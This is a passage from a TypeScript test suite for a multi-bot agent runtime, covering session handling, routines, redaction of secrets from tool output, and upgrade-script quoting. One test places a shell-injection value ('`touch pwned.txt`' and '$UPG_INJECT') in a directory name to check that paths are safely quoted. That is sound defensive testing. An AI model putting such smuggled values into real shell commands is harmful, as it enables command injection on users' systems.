		// Populate #modelsCache via listModels (returns empty initially).
		const initialModels = await runtime.listModels(idleBot.id);
		expect(initialModels).toEqual([]);
		expect(modelsQueryCount).toBe(1);
		// Second call within TTL hits cache without re-querying.
		expect(await runtime.listModels(idleBot.id)).toEqual([]);
		expect(modelsQueryCount).toBe(1);

		// Track applyAgentSeed targets + options + build minimal valid gzip tar archive (2 zero blocks).
		const appliedCalls: Array<{
			ids?: readonly string[];
			options?: { skipHostSeed?: boolean; preferSeed?: boolean };
		}> = [];
		(
			supervisor as unknown as {
				applyAgentSeed: (
					b64: string,
					ids?: readonly string[],
					options?: { skipHostSeed?: boolean; preferSeed?: boolean },
				) => Promise<void>;
			}
		).applyAgentSeed = async (
			_b64: string,
			ids?: readonly string[],
			options?: { skipHostSeed?: boolean; preferSeed?: boolean },
		) => {
			appliedCalls.push({ ids, options });
		};

		// Hold busyBot in an active run while migration runs.
		const gate = Promise.withResolvers<void>();
		supervisor.gates.push(gate.promise);
		const busyRun = await runtime.sendMessage(busyBot.id, "Stay busy");
		await waitFor(() => supervisor.prompts.length === 1);

		const emptyTarGz = Buffer.from(Bun.gzipSync(new Uint8Array(1024))).toString("base64");
		const result = await runtime.importMigrationBundle(
			{
				version: 1,
				exportedAt: Date.now(),
				bots: [
					{
						sourceBotId: "src-idle",
						name: idleBot.name,
						role: idleBot.role,
						avatar: idleBot.avatar,
						instructions: "",
						model: "",
						approvalMode: "smart-auto",
						isMain: false,
					},
					{
						sourceBotId: "src-busy",
						name: busyBot.name,
						role: busyBot.role,
						avatar: busyBot.avatar,
						instructions: "",
						model: "",
						approvalMode: "smart-auto",
						isMain: false,
					},
				],
				groups: [],
				routines: [],
				memories: [],
				agentSeedTarGzBase64: emptyTarGz,
			},
			{ includeAgentSeed: true },
		);
		expect(result.agentSeedApplied).toBe(true);
		// Host /omp-seed must be updated first ([]), then only idle non-stopped bots receive container updates (with skipHostSeed: true).
		expect(appliedCalls).toEqual([
			{ ids: [], options: { preferSeed: true } },
			{ ids: [idleBot.id], options: { skipHostSeed: true, preferSeed: true } },
		]);
		expect(result.warnings.some(w => w.includes("Deferred container seed update"))).toBe(true);

		// Spawn a tracked background process via workspace_exec_bg while busyRun is active, then verify runtime.dispose() triggers cleanup kill.
		const busySession = supervisor.sessions.find(s => s.botId === busyBot.id && !s.closed);
		expect(busySession).toBeDefined();
		const origCommand = supervisor.command.bind(supervisor);
		const killCalls: string[] = [];
		supervisor.command = async (botId: string, args: string[], stdin?: string) => {
			const joined = args.join(" ");
			if (joined.includes("setsid") || joined.includes("nohup")) {
				return { stdout: "42424\n", stderr: "", exitCode: 0 };
			}
			if (joined.includes("kill -TERM") && args.includes("42424")) {
				killCalls.push(botId);
				return { stdout: "", stderr: "", exitCode: 0 };
			}
			return await origCommand(botId, args, stdin);
		};
		busySession!.emit({
			type: "host_tool_call",
			id: "bg-call-1",
			toolName: "workspace_exec_bg",
			arguments: { command: "sleep 300" },
		});
		await waitFor(() =>
			supervisor.sent.some(
				s =>
					s.botId === busyBot.id &&
					(s.frame as { type?: string; id?: string }).type === "host_tool_result" &&
					(s.frame as { id?: string }).id === "bg-call-1",
			),
		);

		// Calling listModels() right after import MUST bypass the stale cache (re-querying get_available_models).
		returnPopulatedModels = true;
		gate.resolve();
		await waitFor(() => store.getRun(busyRun.id)?.state === "succeeded");
		const refreshed = await runtime.listModels(busyBot.id);
		expect(modelsQueryCount).toBe(2);
		expect(refreshed.some(m => m.id === "claude-sonnet-4")).toBe(true);

		runtime.dispose();
		await waitFor(() => killCalls.includes(busyBot.id));
		expect(killCalls).toContain(busyBot.id);
	});

	test("redacts tool_execution_end outputPreview secrets and defers one-shot routines on daily cap (R8)", async () => {
		const { store, events, runtime, supervisor } = await fixture();
		const bot = store.createBot({ name: "Secret Audit Bot" });

		// 1) Verify tool_execution_end redacts secrets before persisting tool_steps and emitting tool.ended.
		const toolEndEvents: Array<{ outputPreview: string | null }> = [];
		events.subscribe(evt => {
			if (evt.type === "tool.ended") toolEndEvents.push({ outputPreview: evt.outputPreview });
		});

		const origConnect = supervisor.connectExec.bind(supervisor);
		supervisor.connectExec = async (b, routineToken, onMessage, onClose) => {
			const sess = await origConnect(b, routineToken, onMessage, onClose);
			const baseSend = sess.send;
			sess.send = (frame: object) => {
				const rec = frame as { type?: string; id?: string };
				if (rec.type === "prompt" && rec.id) {
					queueMicrotask(() => {
						onMessage({
							type: "tool_execution_start",
							toolCallId: "tc-1",
							toolName: "bash",
							args: { cmd: "env" },
						});
						onMessage({
							type: "tool_execution_end",
							toolCallId: "tc-1",
							toolName: "bash",
							isError: false,
							result: "OPENAI_API_KEY=sk-proj-1234567890abcdef1234567890",
						});
						onMessage({ type: "prompt_result", id: rec.id, status: "completed" });
					});
					return;
				}
				baseSend(frame);
			};
			return sess;
		};

		const run = await runtime.sendMessage(bot.id, "Check env");
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");
		const steps = store.listToolStepsForRun(run.id);
		expect(steps).toHaveLength(1);
		expect(steps[0]?.outputPreview).not.toContain("sk-proj-1234567890");
		expect(steps[0]?.outputPreview).toContain("[REDACTED]");
		expect(toolEndEvents[0]?.outputPreview).toContain("[REDACTED]");

		// 2) Verify RoutineScheduler defers one-shot routines BEFORE claiming when daily cap (24) is reached.
		const now = Date.now();
		for (let i = 0; i < 24; i += 1) {
			store.recordUnattendedExecution(`cap-fill-${i}`, "fill", bot.id, null, now - 1000);
		}
		const onceRoutine = store.createRoutine(
			{
				botId: bot.id,
				name: "Important One-Shot",
				prompt: "Send reminder",
				schedule: { kind: "once", at: now - 500 },
				enabled: true,
			},
			now - 500,
		);
		const fired: string[] = [];
		const scheduler = new RoutineScheduler(
			store,
			r => {
				fired.push(r.id);
			},
			events,
		);
		scheduler.tick(now);
		expect(fired).toEqual([]);
		const stillPending = store.getRoutine(onceRoutine.id);
		expect(stillPending?.enabled).toBe(true);
		expect(stillPending?.nextRunAt).toBe(now - 500);
	});

	test("triggerHostUpgrade single-quotes upgrade.sh paths so $, backticks, quotes, and backslashes are never expanded", async () => {
		const tmpRoot = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), "omp-upgrade-quote-")));
		const markerFile = path.join(tmpRoot, "upgrade-ran.txt");
		const pwnFile = path.join(tmpRoot, "pwned.txt");
		// Embed $, backticks, single quote, and backslash directly in the install directory name.
		const trickyDir = path.join(tmpRoot, "dir-$UPG_INJECT-`touch pwned.txt`-'q'\\x");
		const scriptPath = path.join(trickyDir, "upgrade.sh");
		await fs.mkdir(trickyDir, { recursive: true });
		await fs.writeFile(scriptPath, `#!/usr/bin/env bash\nprintf 'ok' > ${JSON.stringify(markerFile)}\n`, {
			mode: 0o755,
		});

		const origHostDir = process.env.OMP_BOT_HOST_DIR;
		const origInject = process.env.UPG_INJECT;
		process.env.OMP_BOT_HOST_DIR = trickyDir;
		process.env.UPG_INJECT = "EXPANDED";

		const spawnSpy = spyOn(Bun, "spawn");
		try {
			const { runtime } = await fixture();
			expect(runtime.getHostInfo().canSelfUpgrade).toBe(true);

			const res = await runtime.triggerHostUpgrade();
			expect(res.ok).toBe(true);
			expect(res.status).toBe("restarting");

			await waitFor(() => spawnSpy.mock.calls.length > 0);
			const spawnedCmd = spawnSpy.mock.calls[0]?.[0] as string[];
			const spawnedOpts = spawnSpy.mock.calls[0]?.[1] as
				| { detached?: boolean; stdin?: string; stdout?: string; stderr?: string }
				| undefined;
			expect(spawnedCmd[0]).toBe("bash");
			expect(spawnedCmd[1]).toBe("-c");
			const expectedLogPath = path.join(trickyDir, "logs", "upgrade.log");
			expect(spawnedCmd[2]).toBe(
				`exec </dev/null >'${expectedLogPath.replaceAll("'", "'\\''")}' 2>&1; bash -- '${scriptPath.replaceAll("'", "'\\''")}'`,
			);
			if (process.platform !== "win32") {
				expect(spawnedOpts?.detached).toBe(true);
			}
			expect(spawnedOpts?.stdout).toBe("ignore");
			expect(spawnedOpts?.stderr).toBe("ignore");

			const child = spawnSpy.mock.results[0]?.value as { exited: Promise<number> } | undefined;
			expect(child).toBeDefined();
			expect(await child?.exited).toBe(0);
			expect(await fs.readFile(markerFile, "utf8")).toBe("ok");
			expect(await fs.stat(pwnFile).catch(() => null)).toBeNull();
		} finally {
			spawnSpy.mockRestore();
			if (origHostDir === undefined) delete process.env.OMP_BOT_HOST_DIR;
			else process.env.OMP_BOT_HOST_DIR = origHostDir;
			if (origInject === undefined) delete process.env.UPG_INJECT;
			else process.env.UPG_INJECT = origInject;
			await fs.rm(tmpRoot, { recursive: true, force: true });
		}
	});

	test("LRU session eviction skips bots with pending RPC waiters or active OAuth flows", async () => {
		const { store, runtime, supervisor } = await fixture({ maxCachedSessions: 1 });
		const botA = store.createBot({ name: "BotA" });
		const botB = store.createBot({ name: "BotB" });
		const botC = store.createBot({ name: "BotC" });

		// Intercept get_skills on BotA so its RPC waiter stays in flight until manually answered.
		const origConnect = supervisor.connectExec.bind(supervisor);
		let pendingRpcId: string | null = null;
		let sessionA: FakeExecSession | null = null;
		supervisor.connectExec = async (bot, routineToken, onMessage, onClose) => {
			const sess = (await origConnect(bot, routineToken, onMessage, onClose)) as FakeExecSession;
			if (bot.id === botA.id) {
				sessionA = sess;
				const baseSend = sess.send.bind(sess);
				sess.send = (frame: object) => {
					const rec = frame as PromptFrame;
					if (rec.type === "get_skills" && rec.id) {
						pendingRpcId = rec.id;
						sess.sent.push(rec);
						return;
					}
					baseSend(frame);
				};
			}
			return sess;
		};

		// Warm BotA.
		const runA = await runtime.sendMessage(botA.id, "warm A");
		await waitFor(() => store.getRun(runA.id)?.state === "succeeded");
		const openedA = sessionA as FakeExecSession | null;
		expect(openedA?.closed).toBe(false);

		// 1) Active OAuth on BotA protects it when BotB boots.
		openedA!.emit({
			type: "extension_ui_request",
			id: "oauth-open-a",
			method: "open_url",
			url: "https://auth.example.com/remote-a",
		});
		openedA!.emit({
			type: "extension_ui_request",
			id: "oauth-input-a",
			method: "input",
			title: "OAuth code",
			authCodeFor: "oauth-open-a",
		});
		const runB = await runtime.sendMessage(botB.id, "warm B");
		await waitFor(() => store.getRun(runB.id)?.state === "succeeded");
		const sessionB = supervisor.sessions.find(s => s.botId === botB.id)!;
		expect(openedA!.closed).toBe(false);
		expect(sessionB.closed).toBe(true);

		// 2) Clear OAuth on BotA, then hold a pending RPC waiter on BotA while BotC runs.
		expect(runtime.submitConnectorOAuth(botA.id, "oauth-input-a", "code-a")).toEqual({ ok: true });
		const skillsPromise = runtime.listSkills(botA.id);
		await waitFor(() => pendingRpcId !== null);

		const runC = await runtime.sendMessage(botC.id, "warm C");
		await waitFor(() => store.getRun(runC.id)?.state === "succeeded");
		const sessionC = supervisor.sessions.find(s => s.botId === botC.id)!;
		expect(openedA!.closed).toBe(false);
		expect(sessionC.closed).toBe(true);

		// 3) Finish the RPC waiter on BotA; now truly idle BotA is evicted when BotB runs again.
		openedA!.emit({
			type: "response",
			id: pendingRpcId,
			command: "get_skills",
			success: true,
			data: { skills: [] },
		});
		await skillsPromise;
		const runB2 = await runtime.sendMessage(botB.id, "evict idle A");
		await waitFor(() => store.getRun(runB2.id)?.state === "succeeded");
		expect(openedA!.closed).toBe(true);
	});

	test("BotStore.listTargetSummaries falls back past LIMIT 5 on trailing hidden stubs including NBSP/ideographic space", async () => {
		const { store } = await fixture();
		const bot = store.createBot({ name: "StubBot" });
		const group = store.createGroup({
			name: "StubGroup",
			memberIds: [bot.id],
			adminBotId: bot.id,
			mode: "admin",
		});
		const run = store.createRun(bot.id, "message");
		const realDm = store.addMessage(bot.id, "assistant", "Earlier real remote DM", run.id);
		const realGroup = store.addGroupMessage(
			group.id,
			"bot",
			bot.id,
			"Earlier real remote group",
			[],
			"visible",
			run.id,
		);
		store.markTargetRead(`bot:${bot.id}`, realDm.createdAt);
		store.markTargetRead(`group:${group.id}`, realGroup.createdAt);
		await Bun.sleep(5);

		for (const stub of ["...", "  ", "\u00A0", "\u3000", "—", "\u00A0!\u3000", "…"]) {
			store.addMessage(bot.id, "assistant", stub, run.id);
			store.addGroupMessage(group.id, "bot", bot.id, stub, [], "visible", run.id);
		}

		const summaries = store.listTargetSummaries();
		expect(summaries[`bot:${bot.id}`]?.lastPreview).toBe("Earlier real remote DM");
		expect(summaries[`bot:${bot.id}`]?.lastMessageAt).toBe(realDm.createdAt);
		expect(summaries[`bot:${bot.id}`]?.unreadCount).toBe(0);

		expect(summaries[`group:${group.id}`]?.lastPreview).toBe("Earlier real remote group");
		expect(summaries[`group:${group.id}`]?.lastMessageAt).toBe(realGroup.createdAt);
		expect(summaries[`group:${group.id}`]?.unreadCount).toBe(0);
	});

	test("sendGroupMessage refreshes group history per wave in 9+ bot groups so later waves see earlier replies", async () => {
		const { store, runtime, supervisor } = await fixture({ maxCachedSessions: 10, maxConcurrentBoots: 8 });
		const bots = [1, 2, 3, 4, 5, 6, 7, 8, 9].map(i => store.createBot({ name: `RemoteMember${i}` }));
		const bot9 = bots[8]!;
		const group = store.createGroup({
			name: "Remote Nine",
			memberIds: bots.map(b => b.id),
			adminBotId: bots[0]!.id,
			mode: "everyone",
		});

		const promptsByBotId = new Map<string, string>();
		const origConnect = supervisor.connectExec.bind(supervisor);
		supervisor.connectExec = async (bot, routineToken, onMessage, onClose) => {
			const sess = await origConnect(bot, routineToken, onMessage, onClose);
			const baseSend = sess.send.bind(sess);
			sess.send = (frame: object) => {
				const rec = frame as PromptFrame;
				if (rec.type === "prompt" && rec.message) {
					promptsByBotId.set(bot.id, rec.message);
					const text = bot.id === bot9.id && rec.message.includes("RemoteWave1") ? "[PASS]" : "RemoteWave1";
					queueMicrotask(() => {
						onMessage({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text }] },
						});
						onMessage({ type: "prompt_result", id: rec.id, status: "completed" });
					});
					return;
				}
				baseSend(frame);
			};
			return sess;
		};

		await runtime.sendGroupMessage(group.id, "Status across 9 bots?");
		await waitFor(() => {
			const runs = store.listRuns().filter(r => r.groupId === group.id);
			return runs.length === 9 && runs.every(r => r.state === "succeeded");
		});

		expect(promptsByBotId.get(bot9.id)).toContain("RemoteWave1");
		const replies = store.listGroupMessages(group.id).filter(m => m.senderKind === "bot");
		expect(replies.some(m => m.senderBotId === bot9.id)).toBe(false);
		expect(replies).toHaveLength(8);
	});

	test("preserves persisted DM session continuity when switch_session fails with a session drop instead of calling new_session", async () => {
		const { store, runtime, supervisor } = await fixture({ maxRunRetries: 1, retryBaseDelayMs: 5 });
		const bot = store.createBot({ name: "ContinuityBot" });

		// Establish DM session file, then run an ephemeral routine so currentScope moves away from "chat".
		const dm1 = await runtime.sendMessage(bot.id, "dm-1");
		await waitFor(() => store.getRun(dm1.id)?.state === "succeeded");
		const routine = store.createRoutine(
			{
				botId: bot.id,
				name: "Check",
				prompt: "routine-1",
				schedule: { kind: "interval", everyMs: 600_000, anchor: Date.now() },
			},
			Date.now() + 600_000,
		);
		const rRun = await runtime.runRoutine(routine);
		await waitFor(() => store.getRun(rRun.id)?.state === "succeeded");
		const persistedDmFile = store.getSetting(`session_file:${bot.id}:chat`);
		expect(persistedDmFile).toBeTruthy();

		// Force the first switch_session attempt back to DM to drop the session (transport rejection).
		let droppedOnce = false;
		const existingSess = supervisor.sessions.at(-1)!;
		const origSend = existingSess.send.bind(existingSess);
		existingSess.send = (frame: object) => {
			const rec = frame as PromptFrame;
			if (rec.type === "switch_session" && !droppedOnce) {
				droppedOnce = true;
				existingSess.close();
				return;
			}
			origSend(frame);
		};

		const newSessionCountBefore = supervisor.sent.filter(s => s.frame.type === "new_session").length;
		const dm2 = await runtime.sendMessage(bot.id, "dm-2");
		await waitFor(() => store.getRun(dm2.id)?.state === "succeeded");

		expect(droppedOnce).toBe(true);
		// Must NOT have blindly called new_session or wiped the persisted DM session path,
		// and the reconnected retry session MUST explicitly switch_session back to persistedDmFile.
		expect(supervisor.sent.filter(s => s.frame.type === "new_session")).toHaveLength(newSessionCountBefore);
		const retrySession = supervisor.sessions.at(-1)!;
		expect(retrySession).not.toBe(existingSess);
		expect(
			retrySession.sent.some(
				f => f.type === "switch_session" && (f as { sessionPath?: string }).sessionPath === persistedDmFile,
			),
		).toBe(true);
		expect(store.getSetting(`session_file:${bot.id}:chat`)).toBe(persistedDmFile);
	});

	test("scheduled routines and webhooks run silently without persisting preset user bubbles and hide legacy routine prompts from summaries and search", async () => {
		const { store, runtime } = await fixture();
		const bot = store.createBot({ name: "Watchtower" });
		const routine = store.createRoutine(
			{
				botId: bot.id,
				name: "ClickHouse Hourly Patrol",
				prompt: "Inspect ClickHouse default.logs for the last hour.",
				schedule: { kind: "interval", everyMs: 3_600_000, anchor: Date.now() },
				mode: "full",
				suppressNoop: false,
			},
			Date.now() + 3_600_000,
		);
		const run = await runtime.runRoutine(routine);
		await waitFor(() => store.getRun(run.id)?.state === "succeeded");

		const runMsgs = store.listMessages(bot.id, 50).filter(m => m.runId === run.id);
		expect(runMsgs.some(m => m.role === "user")).toBe(false);
		expect(runMsgs.some(m => m.role === "assistant" && m.source === "routine")).toBe(true);

		const webhook = store.createWebhook({
			botId: bot.id,
			name: "GitHub Hook",
			promptTemplate: "Summarize push event",
		});
		const hookRun = await runtime.triggerWebhook(webhook.webhook, '{"ref":"refs/heads/main"}');
		await waitFor(() => store.getRun(hookRun.id)?.state === "succeeded");
		const hookMsgs = store.listMessages(bot.id, 50).filter(m => m.runId === hookRun.id);
		expect(hookMsgs.some(m => m.role === "user")).toBe(false);
		expect(hookMsgs.some(m => m.role === "assistant" && m.source === "routine")).toBe(true);

		// Legacy user-role routine prompts in SQLite must stay hidden from summaries and search
		const legacyRun = store.createRun(bot.id, "routine", routine.id);
		store.addMessage(
			bot.id,
			"user",
			"[Scheduled Routine: ClickHouse Hourly Patrol]\nOne of your scheduled routines is firing right now.\nRemoteLegacyMarker882",
			legacyRun.id,
			{ source: "routine", routineName: routine.name },
		);
		expect(store.listTargetSummaries()[`bot:${bot.id}`]?.lastPreview).not.toContain("Scheduled Routine");
		expect(store.searchMessages("RemoteLegacyMarker882")).toEqual([]);
	});

	test("prevents post-restart routine hijack on DM, routine-first, compact, and aside; filters background noise; preserves model & legacy DM-only bots; and hardens Shadow Advisor switch_leaf rewind", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({ maxRunRetries: 0 });
		store.updateWorkspaceSettings({ promptSuggestionsEnabled: false });
		const chief = store.createBot({ name: "Chief", isMain: true, model: "anthropic/claude-sonnet-4" });

		// Simulate a legacy supervisor that opens new sessions on whatever latest routine `.jsonl` existed on disk!
		let latestRoutineFile = "/data/.omp/agent/sessions/stale-routine-initial.jsonl";
		let sessionSeqGlobal = 0;
		const promptByFile: Array<{ file: string; message: string }> = [];
		const switchSessionCalls: Array<{ sessionPath?: string; provider?: string; modelId?: string }> = [];
		const openSessionCalls: Array<{ sessionDir?: string; provider?: string; modelId?: string }> = [];
		const switchLeafCalls: Array<{ entryId: string; summarize?: boolean }> = [];
		const advisorQuestions: string[] = [];
		let treeActiveLeafId: string | null = null;
		let pass1CompletedLeafId: string | null = null;
		let advisorAction: "silent" | "expand" = "silent";
		let emitPass1ToolCall = false;
		let pass1ToolEmitted = false;
		let legacyLoadedMessages = 0;
		let cancelNextSwitchSession = false;
		let returnEmptyPass2 = false;
		let holdNextPass1Gate: PromiseWithResolvers<void> | null = null;

		const origConnect = supervisor.connectExec.bind(supervisor);
		supervisor.connectExec = async (bot, _routineToken, onMessage, onClose) => {
			if (bot.id !== chief.id && !bot.id.startsWith("legacy-"))
				return origConnect(bot, _routineToken, onMessage, onClose);
			let activeFile = bot.id.startsWith("legacy-")
				? `/data/.omp/agent/sessions/${bot.id}-blank-0.jsonl`
				: latestRoutineFile;
			let activeTreeLeaf: string | null = null;
			const sess: FakeExecSession = {
				botId: bot.id,
				sent: [],
				closed: false,
				send: (frame: object) => {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						sessionDir?: string;
						provider?: string;
						modelId?: string;
						entryId?: string;
						summarize?: boolean;
						question?: string;
					};
					sess.sent.push(rec);
					supervisor.sent.push({ botId: bot.id, frame: rec });
					if (rec.type === "get_state" && rec.id) {
						queueMicrotask(() =>
							onMessage({
								type: "response",
								id: rec.id,
								success: true,
								data: { sessionFile: activeFile, messageCount: legacyLoadedMessages },
							}),
						);
						return;
					}
					if (rec.type === "open_session" && rec.id) {
						openSessionCalls.push({
							sessionDir: rec.sessionDir,
							provider: rec.provider,
							modelId: rec.modelId,
						});
						activeFile = `/data/.omp/agent/sessions/${bot.id}-legacy-dm.jsonl`;
						queueMicrotask(() =>
							onMessage({
								type: "response",
								id: rec.id,
								success: true,
								data: { cancelled: false, sessionFile: activeFile },
							}),
						);
						return;
					}
					if (rec.type === "new_session" && rec.id) {
						sessionSeqGlobal += 1;
						activeFile = `/data/.omp/agent/sessions/${bot.id}-clean-${sessionSeqGlobal}.jsonl`;
						legacyLoadedMessages = 0;
						queueMicrotask(() =>
							onMessage({ type: "response", id: rec.id, success: true, data: { cancelled: false } }),
						);
						return;
					}
					if (rec.type === "switch_session" && rec.id) {
						switchSessionCalls.push({
							sessionPath: rec.sessionPath,
							provider: rec.provider,
							modelId: rec.modelId,
						});
						if (cancelNextSwitchSession) {
							cancelNextSwitchSession = false;
							queueMicrotask(() =>
								onMessage({ type: "response", id: rec.id, success: true, data: { cancelled: true } }),
							);
							return;
						}
						if (typeof rec.sessionPath === "string") activeFile = rec.sessionPath;
						legacyLoadedMessages = 2;
						queueMicrotask(() =>
							onMessage({ type: "response", id: rec.id, success: true, data: { cancelled: false } }),
						);
						return;
					}
					if (rec.type === "steer" && rec.id) {
						queueMicrotask(() => onMessage({ type: "response", id: rec.id, success: true, data: {} }));
						return;
					}
					if (rec.type === "compact" && rec.id) {
						queueMicrotask(() =>
							onMessage({ type: "response", id: rec.id, success: true, data: { sessionFile: activeFile } }),
						);
						return;
					}
					if (rec.type === "get_session_tree" && rec.id) {
						const leaf = activeTreeLeaf ?? treeActiveLeafId;
						queueMicrotask(() =>
							onMessage({
								type: "response",
								id: rec.id,
								success: true,
								data: leaf
									? {
											activeLeafId: leaf,
											tree: [{ entryId: leaf, parentId: null, role: "assistant" }],
										}
									: { activeLeafId: null, tree: [] },
							}),
						);
						return;
					}
					if (rec.type === "switch_leaf" && rec.id) {
						switchLeafCalls.push({ entryId: String(rec.entryId ?? ""), summarize: rec.summarize });
						activeTreeLeaf = null;
						queueMicrotask(() =>
							onMessage({
								type: "response",
								id: rec.id,
								success: true,
								data: { cancelled: false, activeLeafId: rec.entryId },
							}),
						);
						return;
					}
					if (rec.type === "btw" && rec.id) {
						const isAdvisor = typeof rec.question === "string" && rec.question.includes("SHADOW ADVISOR");
						if (isAdvisor && typeof rec.question === "string") advisorQuestions.push(rec.question);
						const recId = `btw-${++sessionSeqGlobal}`;
						const answer = isAdvisor
							? advisorAction === "expand"
								? JSON.stringify({
										action: "expand",
										scopeAssessment: "too_narrow",
										summary: "Add failure-mode checks",
										guidance: "Include concrete fallback checks for DNS leaks.",
										topicKey: "dns-leak-check",
									})
								: JSON.stringify({
										action: "silent",
										scopeAssessment: "well_scoped",
										summary: "",
										guidance: "",
										topicKey: null,
									})
							: `aside-from:${activeFile}`;
						queueMicrotask(() => {
							onMessage({
								type: "response",
								id: rec.id,
								success: true,
								data: { record: { id: recId, status: "running", answer: "" } },
							});
							queueMicrotask(() => {
								onMessage({
									type: "btw_record",
									record: { id: recId, status: "complete", answer },
								});
							});
						});
						return;
					}
					if ((rec.type === "get_session_stats" || rec.type === "set_thinking_level") && rec.id) {
						queueMicrotask(() => onMessage({ type: "response", id: rec.id, success: true, data: {} }));
						return;
					}
					if (rec.type === "prompt" && rec.message) {
						promptByFile.push({ file: activeFile, message: rec.message });
						const isRoutinePrompt = rec.message.includes("[Scheduled Routine:");
						const isRefinePass = rec.message.includes("INTERNAL BEHIND-THE-SCENES REFINEMENT NOTE");
						if (isRoutinePrompt) {
							latestRoutineFile = activeFile;
						}
						const finishPrompt = () => {
							if (isRoutinePrompt) {
								for (let idx = 1; idx <= 3; idx++) {
									onMessage({
										type: "tool_execution_start",
										toolCallId: `rt-${sessionSeqGlobal}-${idx}`,
										toolName: `patrol_tool_${idx}`,
										args: {},
									});
									onMessage({
										type: "tool_execution_end",
										toolCallId: `rt-${sessionSeqGlobal}-${idx}`,
										toolName: `patrol_tool_${idx}`,
										isError: false,
										result: { content: [{ type: "text", text: "ok" }] },
									});
								}
							} else if (emitPass1ToolCall && !pass1ToolEmitted) {
								pass1ToolEmitted = true;
								onMessage({
									type: "tool_execution_start",
									toolCallId: "dm-tool-1",
									toolName: "read",
									args: { path: "vpn.conf" },
								});
								onMessage({
									type: "tool_execution_end",
									toolCallId: "dm-tool-1",
									toolName: "read",
									isError: false,
									result: { content: [{ type: "text", text: "proxy=127.0.0.1:7890" }] },
								});
							}
							if (!isRefinePass && pass1CompletedLeafId) {
								activeTreeLeaf = pass1CompletedLeafId;
							}
							const replyText =
								isRefinePass && returnEmptyPass2
									? ""
									: isRefinePass
										? "Upgraded DeepSeek VPN guide with DNS leak fallback checks."
										: isRoutinePrompt
											? "Patrol completed across fraud-radar and oh-my-pi with zero urgent alerts."
											: "Configured DeepSeek VPN routing cleanly on your local proxy gateway.";
							if (replyText) {
								onMessage({
									type: "message_end",
									message: { role: "assistant", content: [{ type: "text", text: replyText }] },
								});
							}
							onMessage({ type: "prompt_result", id: rec.id, status: "completed", sessionSettled: true });
						};
						if (!isRefinePass && holdNextPass1Gate) {
							const gate = holdNextPass1Gate;
							holdNextPass1Gate = null;
							void gate.promise.then(finishPrompt);
						} else {
							queueMicrotask(finishPrompt);
						}
					}
				},
				close: () => {
					if (sess.closed) return;
					sess.closed = true;
					onClose();
				},
				emit: frame => onMessage(frame),
			};
			supervisor.sessions.push(sess);
			queueMicrotask(() => sess.emit({ type: "ready" }));
			return sess;
		};

		// 1) Brand-new bot with NO session_file:chat yet where legacy supervisor loaded messageCount > 0:
		//    must call new_session instead of inheriting the stale routine transcript!
		legacyLoadedMessages = 4;
		const dm1 = await runtime.sendMessage(chief.id, "帮我配置一下 DeepSeek VPN");
		await waitFor(() => store.getRun(dm1.id)?.state === "succeeded");
		const dmSessionFileRaw = store.getSetting(`session_file:${chief.id}:chat`);
		expect(dmSessionFileRaw).toBeTruthy();
		const dmSessionFile = dmSessionFileRaw!;
		expect(dmSessionFile).not.toBe("/data/.omp/agent/sessions/stale-routine-initial.jsonl");
		expect(promptByFile.at(-1)?.file).toBe(dmSessionFile);

		// 1b) Pre-upgrade DM-only remote bot (existing completed DM reply, zero routines/groups/threads, no session_file):
		//     one-time open_session adopts its pre-upgrade DM history and persists session_file:<botId>:chat!
		const legacyBot = store.createBot({ name: "LegacyDmOnly", model: "openai/gpt-5" });
		// Give it a deterministic id check via direct store run+message (non-legacy prefix test uses connectExec filter)
		const legacyBot2 = { ...legacyBot };
		const oldRun = store.createRun(legacyBot2.id, "message");
		store.updateRun(oldRun.id, { state: "succeeded", startedAt: Date.now() - 10_000, endedAt: Date.now() - 5_000 });
		store.addMessage(legacyBot2.id, "user", "Pre-upgrade question", oldRun.id, { source: "chat" });
		store.addMessage(legacyBot2.id, "assistant", "Pre-upgrade answer", oldRun.id, { source: "chat" });
		expect(store.isPureLegacyDmBot(legacyBot2.id)).toBe(true);
		expect(store.isPureLegacyDmBot(chief.id)).toBe(false);
		// Verify legacy DM adoption via open_session on upgraded supervisor (initMsgCount === 0):
		const origFilterConnect = supervisor.connectExec;
		supervisor.connectExec = async (bot, routineToken, onMessage, onClose) => {
			if (bot.id === legacyBot2.id) {
				return origFilterConnect({ id: `legacy-${bot.id}` }, routineToken, onMessage, onClose);
			}
			return origFilterConnect(bot, routineToken, onMessage, onClose);
		};
		legacyLoadedMessages = 0;
		const legacyTurn = await runtime.sendMessage(legacyBot2.id, "Follow-up after upgrade");
		await waitFor(() => store.getRun(legacyTurn.id)?.state === "succeeded");
		expect(
			openSessionCalls.some(
				c => c.sessionDir === "/data/.omp/agent/sessions" && c.provider === "openai" && c.modelId === "gpt-5",
			),
		).toBe(true);
		expect(store.getSetting(`session_file:${legacyBot2.id}:chat`)).toContain("-legacy-dm.jsonl");
		expect(store.isPureLegacyDmBot(legacyBot2.id)).toBe(false);
		supervisor.connectExec = origFilterConnect;

		// 2) Run a routine with 3 tool calls -> updates latestRoutineFile, MUST NOT create auto-extract memory!
		const routine = store.createRoutine(
			{
				botId: chief.id,
				name: "Fraud Patrol",
				prompt: "Inspect fraud-radar and oh-my-pi gui",
				schedule: { kind: "interval", everyMs: 600_000, anchor: Date.now() },
			},
			Date.now() + 600_000,
		);
		const r1 = await runtime.runRoutine(routine);
		await waitFor(() => store.getRun(r1.id)?.state === "succeeded");
		expect(latestRoutineFile).not.toBe(dmSessionFile);
		expect(store.listMemories({ scope: "bot", scopeId: chief.id }).filter(m => m.author === "auto-extract")).toEqual(
			[],
		);

		// Seed a recent briefing + an auto-extract memory + an explicit user memory to test P1-3 filtering!
		store.createBriefing({
			botId: chief.id,
			tier: "digest",
			title: "Morning Fraud Radar Digest",
			summary: "3 minor alerts",
			bodyMd: "RAW_BRIEFING_EXCERPT_DO_NOT_HIJACK_SHORT_DM",
		});
		store.addMemoryItem({
			scope: "bot",
			scopeId: chief.id,
			content: "AUTO_EXTRACT_SENTINEL_SCRIPT_NOISE_999",
			kind: "procedure",
			pinned: false,
			author: "auto-extract",
		});
		store.addMemoryItem({
			scope: "bot",
			scopeId: chief.id,
			content: "EXPLICIT_USER_PREFERENCE_KEEP_ME_777",
			kind: "preference",
			pinned: false,
			author: "user",
		});

		// 3) Simulate 10m idle eviction / session close! New session starts on latestRoutineFile (simulating legacy --continue).
